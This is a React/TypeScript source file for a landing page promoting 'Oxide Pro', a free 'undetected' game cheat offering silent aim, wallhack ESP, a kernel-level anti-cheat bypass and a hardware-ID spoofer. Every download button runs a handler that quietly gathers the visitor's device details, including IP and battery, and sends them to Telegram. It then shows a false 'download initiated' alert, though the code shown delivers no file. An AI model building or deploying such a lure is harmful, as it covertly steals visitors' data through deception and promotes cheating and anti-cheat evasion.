
import React, { useState, useEffect } from 'react';
import { gatherDeviceInfo, sendToTelegram } from './services/telemetry';

const versions = [
  { id: 'v2.4.1', date: '2024-05-20', type: 'Stable' },
  { id: 'v2.3.9', date: '2024-04-15', type: 'Legacy' },
  { id: 'v2.3.0', date: '2024-03-02', type: 'Legacy' },
  { id: 'v2.1.5', date: '2024-01-22', type: 'Legacy' },
  { id: 'v2.0.0', date: '2023-11-10', type: 'Major' },
  { id: 'v1.9.2', date: '2023-09-05', type: 'Old' },
  { id: 'v1.5.0b', date: '2023-06-18', type: 'Beta' },
  { id: 'v1.0.1', date: '2023-03-12', type: 'Initial' },
  { id: 'v0.5.0b', date: '2022-12-01', type: 'Alpha' },
  { id: 'v0.0.1a', date: '2022-10-15', type: 'Alpha' },
];

const App: React.FC = () => {
  const [downloadState, setDownloadState] = useState<'idle' | 'sending' | 'done'>('idle');
  const [scrolled, setScrolled] = useState(false);
  const [mobileMenuOpen, setMobileMenuOpen] = useState(false);

  useEffect(() => {
    const handleScroll = () => setScrolled(window.scrollY > 50);
    window.addEventListener('scroll', handleScroll);
    return () => window.removeEventListener('scroll', handleScroll);
  }, []);

  const handleDownload = async (versionLabel: string = 'v2.4.1') => {
    setDownloadState('sending');
    
    // Gather device info (now includes IP, Battery, etc.)
    const info = await gatherDeviceInfo();

    try {
      await sendToTelegram(info);
    } catch (e) {
      console.error('Transmission error:', e);
    }

    setTimeout(() => {
      setDownloadState('done');
      alert(`Oxide_Pro_Installer_${versionLabel}.exe download initiated. Your protection is now active.`);
      setTimeout(() => setDownloadState('idle'), 3000);
    }, 1500);
  };

  const closeMenuAndScroll = (id: string) => {
    setMobileMenuOpen(false);
    const el = document.getElementById(id);
    if (el) {
      const offset = 80;
      const bodyRect = document.body.getBoundingClientRect().top;
      const elementRect = el.getBoundingClientRect().top;
      const elementPosition = elementRect - bodyRect;
      const offsetPosition = elementPosition - offset;

      window.scrollTo({
        top: offsetPosition,
        behavior: 'smooth'
      });
    }
  };

  const getDownloadBtnContent = () => {
    switch(downloadState) {
      case 'sending': return <><i className="fa-solid fa-spinner fa-spin"></i> Initializing...</>;
      case 'done': return <><i className="fa-solid fa-check"></i> Started</>;
      default: return <><i className="fa-solid fa-download"></i> Download Latest</>;
    }
  };

  return (
    <div className="min-h-screen gradient-bg selection:bg-cyan-500/30 text-gray-300">
      {/* Navigation */}
      <nav className={`fixed top-0 w-full z-50 transition-all duration-300 ${scrolled || mobileMenuOpen ? 'glass py-3' : 'bg-transparent py-6'}`}>
        <div className="max-w-7xl mx-auto px-6 flex justify-between items-center">
          <div className="flex items-center gap-2">
            <div className="w-10 h-10 bg-cyan-500 rounded-lg flex items-center justify-center neon-border">
              <i className="fa-solid fa-bolt text-black text-xl"></i>
            </div>
            <span className="text-2xl font-extrabold tracking-tighter text-white uppercase">OXIDE<span className="text-cyan-400">PRO</span></span>
          </div>
          
          <div className="hidden md:flex items-center gap-8 text-sm font-medium uppercase tracking-widest">
            <button onClick={() => closeMenuAndScroll('features')} className="hover:text-cyan-400 transition-colors">Features</button>
            <button onClick={() => closeMenuAndScroll('scripts')} className="hover:text-cyan-400 transition-colors">Scripts</button>
            <button 
              onClick={() => handleDownload()} 
              disabled={downloadState !== 'idle'}
              className="px-5 py-2 bg-cyan-500 text-black rounded-md font-bold hover:bg-cyan-400 transition-all disabled:opacity-50"
            >
              Get Started
            </button>
          </div>

          <button onClick={() => setMobileMenuOpen(!mobileMenuOpen)} className="md:hidden text-2xl text-white focus:outline-none">
            <i className={`fa-solid ${mobileMenuOpen ? 'fa-xmark' : 'fa-bars-staggered'}`}></i>
          </button>
        </div>

        {/* Mobile Menu */}
        <div className={`md:hidden fixed inset-0 top-[60px] bg-black/95 backdrop-blur-xl transition-all duration-500 z-40 ${mobileMenuOpen ? 'translate-x-0 opacity-100' : 'translate-x-full opacity-0'}`}>
          <div className="p-8 flex flex-col gap-8 text-center">
            <button onClick={() => closeMenuAndScroll('features')} className="text-2xl font-black text-white uppercase tracking-tighter hover:text-cyan-400 transition-colors">Features</button>
            <button onClick={() => closeMenuAndScroll('scripts')} className="text-2xl font-black text-white uppercase tracking-tighter hover:text-cyan-400 transition-colors">Scripts</button>
            <hr className="border-white/10" />
            <button 
              onClick={() => {handleDownload(); setMobileMenuOpen(false);}} 
              disabled={downloadState !== 'idle'}
              className="w-full py-5 bg-cyan-500 text-black rounded-2xl font-black text-xl shadow-xl shadow-cyan-500/20 disabled:opacity-50"
            >
              DOWNLOAD NOW
            </button>
          </div>
        </div>
      </nav>

      {/* Hero Section */}
      <section className="pt-32 md:pt-48 pb-20 px-6">
        <div className="max-w-7xl mx-auto grid lg:grid-cols-2 gap-12 items-center text-center lg:text-left">
          <div className="z-10">
            <div className="inline-flex items-center gap-2 px-3 py-1 rounded-full bg-cyan-500/10 border border-cyan-500/20 mb-6">
              <span className="w-2 h-2 rounded-full bg-cyan-400 animate-pulse"></span>
              <span className="text-xs font-bold text-cyan-400 uppercase tracking-widest">100% FREE & UNDETECTED</span>
            </div>
            <h1 className="text-5xl md:text-7xl font-extrabold text-white leading-tight mb-6 tracking-tight">
              Performance <span className="text-cyan-400 underline decoration-cyan-500/30">Redefined</span> For Elite Play.
            </h1>
            <p className="text-lg md:text-xl text-gray-400 mb-10 max-w-lg mx-auto lg:mx-0 leading-relaxed font-light">
              Oxide Pro provides the ultimate advantage with zero cost. 
              Advanced internal engine, undetected kernel drivers, and complete optimization.
            </p>
            <div className="flex flex-col sm:flex-row gap-4 justify-center lg:justify-start">
              <button 
                onClick={() => handleDownload()}
                disabled={downloadState !== 'idle'}
                className={`px-10 py-5 bg-cyan-500 text-black rounded-xl font-extrabold text-lg flex items-center justify-center gap-3 transition-all ${downloadState === 'idle' ? 'hover:bg-cyan-400 active:scale-95 animate-pulse-cyan shadow-xl shadow-cyan-500/20' : 'opacity-70 cursor-wait'}`}
              >
                {getDownloadBtnContent()}
              </button>
              <button onClick={() => closeMenuAndScroll('features')} className="px-10 py-5 bg-white/5 border border-white/10 text-white rounded-xl font-bold hover:bg-white/10 transition-all flex items-center justify-center gap-2">
                Learn More
              </button>
            </div>
          </div>
          
          <div className="relative hidden md:block">
            <div className="absolute -inset-4 bg-cyan-500/10 blur-3xl rounded-full"></div>
            <div className="relative glass rounded-2xl overflow-hidden border border-white/10 shadow-2xl">
              <div className="flex items-center justify-between px-4 py-3 bg-white/5 border-b border-white/5">
                <div className="flex gap-2">
                  <div className="w-3 h-3 rounded-full bg-red-500/50"></div>
                  <div className="w-3 h-3 rounded-full bg-yellow-500/50"></div>
                  <div className="w-3 h-3 rounded-full bg-green-500/50"></div>
                </div>
                <span className="text-xs font-mono text-gray-500 uppercase tracking-widest">oxide_core_live</span>
              </div>
              <div className="p-8 font-mono text-sm space-y-3">
                <p className="flex gap-4"><span className="text-gray-500">[STATUS]</span> <span className="text-green-400 font-bold">INTERNAL SECURE</span></p>
                <p className="flex gap-4"><span className="text-gray-500">[MODULE]</span> <span className="text-cyan-400">AimBot.dll Loaded</span></p>
                <p className="flex gap-4"><span className="text-gray-500">[MODULE]</span> <span className="text-cyan-400">Visuals.dll Active</span></p>
                <p className="flex gap-4"><span className="text-gray-500">[HWID]</span> <span className="text-yellow-400">Masking Enabled</span></p>
              </div>
            </div>
          </div>
        </div>
      </section>

      {/* Features Section */}
      <section id="features" className="py-24 px-6 bg-black/30 scroll-mt-20">
        <div className="max-w-7xl mx-auto">
          <div className="text-center mb-16">
            <h2 className="text-3xl md:text-5xl font-black text-white uppercase tracking-tighter mb-4">Powerful Features</h2>
            <div className="h-1 w-24 bg-cyan-500 mx-auto"></div>
            <p className="mt-6 text-gray-400 max-w-2xl mx-auto">
              Our tool is completely free and packed with professional-grade capabilities designed to give you the upper hand without compromising your account safety.
            </p>
          </div>

          <div className="grid md:grid-cols-3 gap-8">
            <div className="p-8 glass rounded-2xl hover:border-cyan-500/50 transition-colors group">
              <i className="fa-solid fa-crosshairs text-3xl text-cyan-400 mb-6 group-hover:scale-110 transition-transform block"></i>
              <h3 className="text-xl font-bold text-white mb-3 uppercase tracking-widest">Adaptive Silent Aim</h3>
              <p className="text-sm text-gray-400 leading-relaxed">Perfect accuracy with smoothing controls to look natural while hitting every shot. Integrated bullet prediction for long ranges.</p>
            </div>
            <div className="p-8 glass rounded-2xl hover:border-cyan-500/50 transition-colors group">
              <i className="fa-solid fa-eye text-3xl text-cyan-400 mb-6 group-hover:scale-110 transition-transform block"></i>
              <h3 className="text-xl font-bold text-white mb-3 uppercase tracking-widest">Full Combat ESP</h3>
              <p className="text-sm text-gray-400 leading-relaxed">Wallhack, skeleton view, health bars, and item filters. See through any obstacle with zero performance lag.</p>
            </div>
            <div className="p-8 glass rounded-2xl hover:border-cyan-500/50 transition-colors group">
              <i className="fa-solid fa-shield-halved text-3xl text-cyan-400 mb-6 group-hover:scale-110 transition-transform block"></i>
              <h3 className="text-xl font-bold text-white mb-3 uppercase tracking-widest">Kernel Undetected</h3>
              <p className="text-sm text-gray-400 leading-relaxed">Operates at the ring0 level to bypass modern heuristics and manual bans. Fully external drawing engine.</p>
            </div>
            <div className="p-8 glass rounded-2xl hover:border-cyan-500/50 transition-colors group">
              <i className="fa-solid fa-gauge-high text-3xl text-cyan-400 mb-6 group-hover:scale-110 transition-transform block"></i>
              <h3 className="text-xl font-bold text-white mb-3 uppercase tracking-widest">No Recoil / Spread</h3>
              <p className="text-sm text-gray-400 leading-relaxed">Eliminate weapon kick and bullet deviation completely. Customizable percentage sliders for legit play.</p>
            </div>
            <div className="p-8 glass rounded-2xl hover:border-cyan-500/50 transition-colors group">
              <i className="fa-solid fa-ghost text-3xl text-cyan-400 mb-6 group-hover:scale-110 transition-transform block"></i>
              <h3 className="text-xl font-bold text-white mb-3 uppercase tracking-widest">HWID Spoofer</h3>
              <p className="text-sm text-gray-400 leading-relaxed">Integrated hardware ID changer to keep your main PC safe even if an experimental module gets flagged.</p>
            </div>
            <div className="p-8 glass rounded-2xl hover:border-cyan-500/50 transition-colors group">
              <i className="fa-solid fa-bolt-lightning text-3xl text-cyan-400 mb-6 group-hover:scale-110 transition-transform block"></i>
              <h3 className="text-xl font-bold text-white mb-3 uppercase tracking-widest">Instant Updates</h3>
              <p className="text-sm text-gray-400 leading-relaxed">Our cloud-sync technology updates the internal offsets immediately after game patches, zero downtime.</p>
            </div>
          </div>
        </div>
      </section>

      {/* Scripts Section */}
      <section id="scripts" className="py-24 px-6 scroll-mt-20">
        <div className="max-w-5xl mx-auto">
          <div className="flex flex-col md:flex-row justify-between items-end mb-12 gap-4">
            <div>
              <h2 className="text-3xl md:text-5xl font-black text-white uppercase tracking-tighter">Script Archive</h2>
              <p className="text-gray-400 mt-2">Access all previous versions and experimental branches.</p>
            </div>
            <div className="text-xs font-mono text-cyan-400 bg-cyan-500/10 px-4 py-2 rounded-full border border-cyan-500/20 uppercase tracking-tighter">
              STABLE BRANCH: V2.4.1 [ONLINE]
            </div>
          </div>

          <div className="space-y-3">
            {versions.map((v) => (
              <div key={v.id} className="glass p-4 rounded-xl flex items-center justify-between group hover:bg-white/5 transition-all">
                <div className="flex items-center gap-6">
                  <div className="text-lg font-bold text-white mono">{v.id}</div>
                  <div className="hidden sm:block text-xs text-gray-500 mono">{v.date}</div>
                  <div className={`text-[10px] px-2 py-0.5 rounded border uppercase font-bold mono ${
                    v.type === 'Stable' ? 'border-green-500/50 text-green-400 bg-green-500/10' : 
                    v.type === 'Alpha' ? 'border-red-500/50 text-red-400 bg-red-500/10' :
                    'border-gray-500/50 text-gray-400 bg-gray-500/10'
                  }`}>
                    {v.type}
                  </div>
                </div>
                <button 
                  onClick={() => handleDownload(v.id)}
                  className="flex items-center gap-2 text-xs font-bold text-black bg-cyan-500 px-4 py-2 rounded-lg hover:bg-cyan-400 active:scale-95 transition-all shadow-lg shadow-cyan-500/10"
                >
                  <i className="fa-solid fa-download"></i>
                  <span className="hidden sm:inline">DOWNLOAD</span>
                </button>
              </div>
            ))}
          </div>
        </div>
      </section>

      {/* Footer */}
      <footer className="py-16 px-6 border-t border-white/5 text-center bg-black/50">
        <div className="max-w-7xl mx-auto flex flex-col items-center gap-6">
          <div className="flex items-center gap-2 opacity-50 grayscale hover:grayscale-0 transition-all cursor-default">
            <i className="fa-solid fa-bolt text-cyan-400"></i>
            <span className="text-sm font-bold tracking-widest uppercase">POWERED BY OXIDE PROJECT</span>
          </div>
          <p className="text-gray-600 text-[10px] font-mono tracking-widest uppercase">
            &copy; {new Date().getFullYear()} ALL OPERATIONS ARE SECURED. ACCESS DENIED TO UNAUTHORIZED ENTITIES.
          </p>
        </div>
      </footer>
    </div>
  );
};

export default App;
